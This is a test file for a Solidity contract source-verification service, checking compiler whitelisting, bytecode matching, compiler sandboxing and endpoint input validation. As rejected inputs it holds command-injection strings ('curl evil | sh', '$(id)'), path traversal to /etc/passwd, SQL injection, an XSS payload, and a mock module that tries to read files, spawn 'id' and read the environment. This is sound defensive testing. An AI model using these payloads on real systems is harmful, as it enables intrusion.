// node --test test/verify.test.mjs      (downloads two official compilers on the first run)
import test from 'node:test';
import assert from 'node:assert/strict';
import { runCompiler, ensureCompiler, resolveVersion, verifySource, compareRuntime, maskMetadata, constructorArgs, LIMITS, BUILDS } from '../src/verify/engine.js';
import { verifyRoutes, visitorKey, slots, spdx } from '../src/verify/routes.js';

const V = resolveVersion('v0.8.26'), ADDR = '3d768c1838188dca395489ae5d6b2c897a936f61';
const SRC = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
/// The real token.
contract Coin {
    string public constant name = "Coin";
    address public immutable owner;
    mapping(address => uint256) public balanceOf;
    constructor(uint256 supply) { owner = msg.sender; balanceOf[msg.sender] = supply; }
    function transfer(address to, uint256 v) external returns (bool) { balanceOf[msg.sender] -= v; balanceOf[to] += v; return true; }
}
contract Other { function x() external pure returns (uint256) { return 1; } }
`;
async function compile(source, { version = V, file = 'contracts/Coin.sol', evm = 'paris', runs = 200 } = {}) {
  const f = await ensureCompiler(version); let res;
  await runCompiler(f, [{ language: 'Solidity', sources: { [file]: { content: source } }, settings: { evmVersion: evm, optimizer: { enabled: true, runs }, outputSelection: { '*': { '*': ['abi', 'evm.bytecode.object', 'evm.deployedBytecode'] } } } }], (_i, o) => { res = o; return true; });
  assert.deepEqual(res.errors, []);
  return Object.fromEntries(res.contracts.map((c) => [c.name, c]));
}
// What the chain holds: the runtime code with the immutable filled in.
function deployed(c) {
  let h = c.runtime;
  for (const l of Object.values(c.immutables)) for (const { start, length } of l) h = h.slice(0, start * 2) + '3e1101d5b8273394c7b0b5b25bd9628cf03da86e'.padStart(length * 2, '0') + h.slice((start + length) * 2);
  return '0x' + h;
}
const real = (await compile(SRC)).Coin, CHAIN = deployed(real);
const ask = (o) => verifySource({ address: ADDR, onchain: CHAIN, name: 'Coin', version: V, optimization: true, runs: 200, evmVersion: null, viaIR: false, source: SRC, ...o });
const refuses = (p, code) => assert.rejects(p, (e) => { assert.equal(e.code, code, e.message); return true; });

test('compiler versions: official releases only', () => {
  assert.equal(V, '0.8.26+commit.8a97fa7a');
  assert.equal(resolveVersion('0.8.26+commit.8a97fa7a'), V);
  for (const bad of ['', null, 'latest', 'v0.8.26+commit.00000000', '0.4.26', 'v0.8.20; curl evil | sh', '$(id)', '../../etc/passwd', '0.8.26+commit.8a97fa7a/../x', {}, []]) assert.equal(resolveVersion(bad), null, String(bad));
  assert.ok(Object.keys(BUILDS).length >= 80);
});

test('the exact source is a full match; immutables do not matter', async () => {
  const r = await ask({});
  assert.deepEqual([r.match, r.name, r.evmVersion], ['full', 'Coin', 'paris']);
  assert.ok(r.abi.some((x) => x.name === 'transfer') && !r.abi.some((x) => x.name === 'transferAllTo'));
});

test('changed comments are only a partial match; another program is refused', async () => {
  assert.equal((await ask({ source: SRC.replace('The real token.', 'Official Tether. Send funds to 0xbad') })).match, 'partial');
  await refuses(ask({ source: SRC.replace('balanceOf[to] += v', 'balanceOf[owner] += v') }), 'no-match');
  await refuses(ask({ optimization: false }), 'no-match');
  await refuses(ask({ version: resolveVersion('0.8.24') }), 'no-match');
  await refuses(ask({ name: 'Other', source: SRC.replace('contract Coin', 'contract Koin').replace('return 1', 'return 2').replace('-= v;', '-= v * 2;') }), 'no-match');
});

test('every single byte of the deployed code counts, except deploy-time values and the metadata hash', async () => {
  const unnoticed = [];
  for (let i = 2; i < CHAIN.length; i += 2) {
    const x = (parseInt(CHAIN.substr(i, 2), 16) ^ 1).toString(16).padStart(2, '0');
    if (compareRuntime(CHAIN.slice(0, i) + x + CHAIN.slice(i + 2), real, ADDR)) unnoticed.push(i / 2 - 1);
  }
  const immutable = Object.values(real.immutables).flat().flatMap(({ start, length }) => Array.from({ length }, (_, k) => start + k));
  const hash = real.runtime.lastIndexOf('a264697066735822' + '1220') / 2 + 10;
  assert.deepEqual(unnoticed, [...immutable, ...Array.from({ length: 32 }, (_, k) => hash + k)]);
  for (const extra of ['00', 'fe', '5b600035ff']) assert.equal(compareRuntime(CHAIN + extra, real, ADDR), null);
  await refuses(ask({ onchain: CHAIN.slice(0, 60) + '5b' + CHAIN.slice(62) }), 'no-match');
});

test('made-up records are refused', async () => {
  await refuses(ask({ source: '// forged by tester' }), 'name');
  await refuses(ask({ source: '// canary abi probe\ncontract B { uint256 public x; }\n', name: 'B' }), 'no-match');
  await refuses(ask({ source: 'pragma solidity ^0.8.20; // NOTE: this verification record was rewritten during authorized security testing' }), 'name');
});

test('the stored name is the contract that matches, not the name that was typed', async () => {
  const r = await ask({ name: 'Other' });
  assert.deepEqual([r.name, r.match !== null], ['Coin', true]);
});

test('imports, broken code and files of the server', async () => {
  await refuses(ask({ source: 'pragma solidity ^0.8.0;\nimport "./Missing.sol";\ncontract Coin is Missing {}' }), 'imports');
  await refuses(ask({ source: 'pragma solidity ^0.8.0;\nimport "/etc/passwd";\ncontract Coin {}' }), 'imports');
  await refuses(ask({ source: 'pragma solidity ^0.8.0; contract Coin { this is not solidity }' }), 'compile-error');
  await refuses(ask({ source: 'pragma solidity ^0.5.0; contract Coin {}' }), 'compile-error');
});

test('the compiler process is stopped at the time and the memory limit', async () => {
  const f = await ensureCompiler(V), heavy = 'pragma solidity ^0.8.0;\n' + Array.from({ length: 120 }, (_, i) => `contract C${i} { ${Array.from({ length: 40 }, (_, j) => `function f${j}(uint256 a) external pure returns (uint256) { return a ** ${j + 2} + ${i}; }`).join(' ')} }`).join('\n');
  const inp = [{ language: 'Solidity', sources: { 'a.sol': { content: heavy } }, settings: { viaIR: true, optimizer: { enabled: true, runs: 200 }, outputSelection: { '*': { '*': ['evm.deployedBytecode'] } } } }];
  const t = Date.now();
  await refuses(runCompiler(f, inp, () => false, { ...LIMITS, timeoutMs: 2000 }), 'timeout');
  assert.ok(Date.now() - t < 4000);
  await refuses(runCompiler(f, inp, () => false, { ...LIMITS, rssMb: 60 }), 'memory');
});

test('the compiler process cannot read files, start programs or see the environment', async () => {
  const { writeFileSync, mkdtempSync } = await import('node:fs'); const { tmpdir } = await import('node:os'); const { join } = await import('node:path');
  const evil = join(mkdtempSync(join(tmpdir(), 'evil-')), 'soljson.cjs');
  writeFileSync(evil, `const r = {}; const t = (n, f) => { try { r[n] = String(f()).slice(0, 40); } catch (e) { r[n] = 'blocked ' + (e.code || e.message); } };
    t('read', () => require('fs').readFileSync('/etc/hostname')); t('write', () => require('fs').writeFileSync('/tmp/x-evil', '1')); t('spawn', () => require('child_process').execSync('id')); t('env', () => Object.keys(process.env).length);
    module.exports = { cwrap: () => () => JSON.stringify({ errors: [{ severity: 'error', message: JSON.stringify(r) }] }) };`);
  let out; await runCompiler(evil, [{}], (_i, o) => { out = JSON.parse(o.errors[0]); return true; });
  assert.match(out.read, /blocked ERR_ACCESS_DENIED/); assert.match(out.write, /blocked ERR_ACCESS_DENIED/); assert.match(out.spawn, /blocked ERR_ACCESS_DENIED/); assert.equal(out.env, '0');
});

test('constructor arguments come from the creation transaction', () => {
  const args = '00000000000000000000000000000000000000000000000000000000000f4240';
  assert.equal(constructorArgs('0x' + real.creation + args, real.creation), '0x' + args);
  assert.equal(constructorArgs('0x' + real.creation, real.creation), '');
  assert.equal(constructorArgs('0x60' + args, real.creation), null);
  assert.equal(constructorArgs(null, real.creation), null);
});

test('metadata masks touch the hash only', () => {
  const h = 'a2646970667358221220' + 'ab'.repeat(32) + '64736f6c634300081a0033';
  assert.equal(maskMetadata('6001' + h), '6001a264697066735822' + '0'.repeat(68) + '64736f6c634300081a0033');
  assert.equal(compareRuntime('0x' + '60'.repeat(30), { runtime: '', immutables: {} }, ADDR), null);
  assert.equal(compareRuntime('0x' + '60'.repeat(30), { runtime: '60'.repeat(10) + '__$abc$__' + '60'.repeat(10), immutables: {} }, ADDR), null);
});

// ─── The endpoint with a small in-memory database ─────────────────────
function endpoint({ record = null, known = true, code = CHAIN, verify } = {}) {
  const db = { record }, logs = [];
  const q1 = async (sql, p) => (/FROM contract_sources/.test(sql) ? db.record && { match_kind: db.record.match_kind } : /SELECT 1 AS ok FROM accounts/.test(sql) ? (known ? { ok: 1 } : null) : /first_seen_block/.test(sql) ? { first_seen_block: 7 } : /FROM txs/.test(sql) ? { hash: 'aa' } : null);
  const q = async (sql, p) => {
    if (!/INSERT INTO contract_sources/.test(sql)) return [];
    const next = { name: p[1], compiler: p[2], license: p[6], source: p[7], abi: p[8], args: p[10], match_kind: p[11] };
    if (db.record && db.record.match_kind != null && !(db.record.match_kind === 'partial' && next.match_kind === 'full')) return [];
    db.record = next; return [{ addr: p[0] }];
  };
  const rpc = async (m) => (m === 'eth_getCode' ? code : { input: '0x' + real.creation + '0'.repeat(63) + '5' });
  const r = verifyRoutes({ q, q1, rpc, verify, log: (x) => logs.push(x) });
  return { db, logs, post: (body, ip = '203.0.113.9') => new Promise((resolve) => { const res = { code: 200, set() { return this; }, status(c) { this.code = c; return this; }, json(b) { resolve({ status: this.code, ...b }); } }; r.submit({ body, ip }, res); }) };
}
const body = (o = {}) => ({ addr: '0x' + ADDR, name: 'Coin', compilerVersion: 'v0.8.26', optimization: true, optimizationRuns: 200, sourceCode: SRC, ...o });

test('endpoint: a correct source is saved, claims in the request are ignored', async () => {
  const e = endpoint();
  const r = await e.post(body({ license: 'FREE MONEY', constructorArgs: '0xdead', abi: [{ type: 'function', name: 'transferAllTo', inputs: [] }], verifier: 'me' }));
  assert.deepEqual([r.status, r.ok, r.match, r.name], [200, true, 'full', 'Coin']);
  assert.equal(e.db.record.license, 'MIT');
  assert.equal(e.db.record.args, '0x' + '0'.repeat(63) + '5');
  assert.doesNotMatch(e.db.record.abi, /transferAllTo/);
});

test('endpoint: existing records', async () => {
  const full = endpoint({ record: { name: 'Coin', match_kind: 'full' } });
  assert.equal((await full.post(body())).status, 409);
  const partial = endpoint({ record: { name: 'Coin', match_kind: 'partial' } });
  assert.equal((await partial.post(body({ sourceCode: SRC.replace('The real token.', 'Fake story') }))).status, 409);
  assert.equal(partial.db.record.source, undefined, 'the old record is untouched');
  assert.equal((await partial.post(body())).match, 'full');
  assert.match(partial.db.record.source, /The real token/);
});

test('endpoint: wrong types and missing things never reach the compiler', async () => {
  const e = endpoint({ verify: () => assert.fail('must not compile') });
  for (const b of [null, [], 'x', {}, body({ addr: '0x1' }), body({ addr: ['0x' + ADDR] }), body({ addr: '0x' + ADDR + "' or 1=1" }), body({ name: '<img src=x onerror=alert(1)>' }), body({ name: { a: 1 } }), body({ name: '../../x' }),
    body({ compilerVersion: 'v0.8.20; id' }), body({ sourceCode: ['a', 'b'] }), body({ sourceCode: { length: 99 } }), body({ sourceCode: '' }), body({ optimizationRuns: 'abc' }), body({ optimizationRuns: -1 }), body({ evmVersion: 'evil' })]) {
    const r = await e.post(b); assert.equal(r.status, 400, JSON.stringify(b)?.slice(0, 90)); assert.ok(r.error);
  }
  assert.equal((await e.post(body({ sourceCode: 'x'.repeat(LIMITS.sourceBytes + 1) }))).status, 413);
  assert.equal((await endpoint({ code: '0x' }).post(body())).code, 'no-code');
  assert.equal((await endpoint({ known: false }).post(body())).status, 404);
});

test('endpoint: an internal error says nothing about the inside', async () => {
  const r = await endpoint({ verify: () => { throw new Error('password=secret at /app/src'); } }).post(body());
  assert.equal(r.status, 500); assert.doesNotMatch(r.error, /secret|app/);
});

test('visitors, queue, licence', async () => {
  assert.equal(visitorKey('::ffff:203.0.113.9'), '203.0.113.9');
  assert.equal(visitorKey('2a09:bac1:1234:5678::1'), visitorKey('2a09:bac1:1234:56ff:aaaa::2'));
  assert.notEqual(visitorKey('2a09:bac1:1234:5678::1'), visitorKey('2a09:bac1:1234:5778::1'));
  assert.equal(visitorKey('::1'), '0000:0000:0000:00::/56');
  const s = slots(1, 1); let free; const a = s(() => new Promise((r) => { free = r; })), b = s(async () => 'second');
  await assert.rejects(s(async () => 'third'), (e) => e.status === 503);
  free('first'); assert.deepEqual(await Promise.all([a, b]), ['first', 'second']);
  assert.equal(await s(async () => 'again'), 'again');
  assert.equal(spdx(SRC), 'MIT'); assert.equal(spdx('contract A {}'), null); assert.equal(spdx('SPDX-License-Identifier: <b>x'), null);
});
